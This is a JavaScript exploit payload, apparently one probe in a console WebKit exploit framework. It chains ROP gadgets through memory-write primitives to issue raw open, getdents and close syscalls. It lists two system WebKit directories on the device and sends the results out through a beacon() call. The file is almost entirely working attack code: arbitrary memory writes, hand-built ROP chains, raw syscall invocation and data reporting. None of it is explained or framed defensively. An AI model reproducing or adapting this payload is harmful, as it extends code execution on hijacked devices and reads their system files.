// probe212 — inventory the VSH shell and browser WebKit data dirs.
//
//   round 0: list /user/system/webkit/shell
//   round 1: list /user/system/webkit/webbrowser
const p212_SYS_OPEN = 5;
const p212_SYS_CLOSE = 6;
const p212_SYS_GETDENTS = 0x110;
const p212_O_RDONLY = 0;
const p212_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

const p212_DIRS = ['/user/system/webkit/shell', '/user/system/webkit/webbrowser'];

let p212_abuf = 0;
let p212_fd = 0;
let p212_dbuf = [];
let p212_count = [];

function p212_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p212_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p212_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p212_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p212_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p212_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p212_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p212_abuf = malloc(0x100);
  p212_fd = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p212_abuf + i, 0);
  write64(p212_fd, 0);
  for (let i = 0; i < p212_DIRS.length; i++) {
    p212_dbuf.push(malloc(0x2000));
    p212_count.push(malloc(8));
    for (let j = 0; j < 0x2000; j++) write8(p212_dbuf[i] + j, 0);
    write64(p212_count[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const plan = [p212_write_string_raw(T, p212_abuf, p212_DIRS[round])];
  const open_raw = p212_call(T, p212_SYS_OPEN, [p212_abuf, p212_O_RDONLY | p212_O_DIRECTORY]);
  open_raw.push(T.pop_rdi, p212_fd, T.store_rax);
  plan.push({ raw: open_raw, tag: 'open_dir' });
  plan.push({ raw: p212_fd_call(T, p212_SYS_GETDENTS, [T.pop_rsi, p212_dbuf[round], T.pop_rdx, 0x2000]), tag: 'getdents' });
  plan.push({ raw: [T.pop_rdi, p212_count[round], T.store_rax], tag: 'save_count' });
  plan.push({ raw: p212_fd_call(T, p212_SYS_CLOSE, []), tag: 'close_dir' });
  return plan;
}

function p212_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 80) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 2;
}

function poc_finish() {
  let text = '';
  for (let i = 0; i < p212_DIRS.length; i++) {
    const c = p212_u32(p212_count[i]);
    text += `|d${i}=${p212_DIRS[i]}:${c}:${p212_parse(p212_dbuf[i], c)}`;
  }
  beacon('P212', text);
}
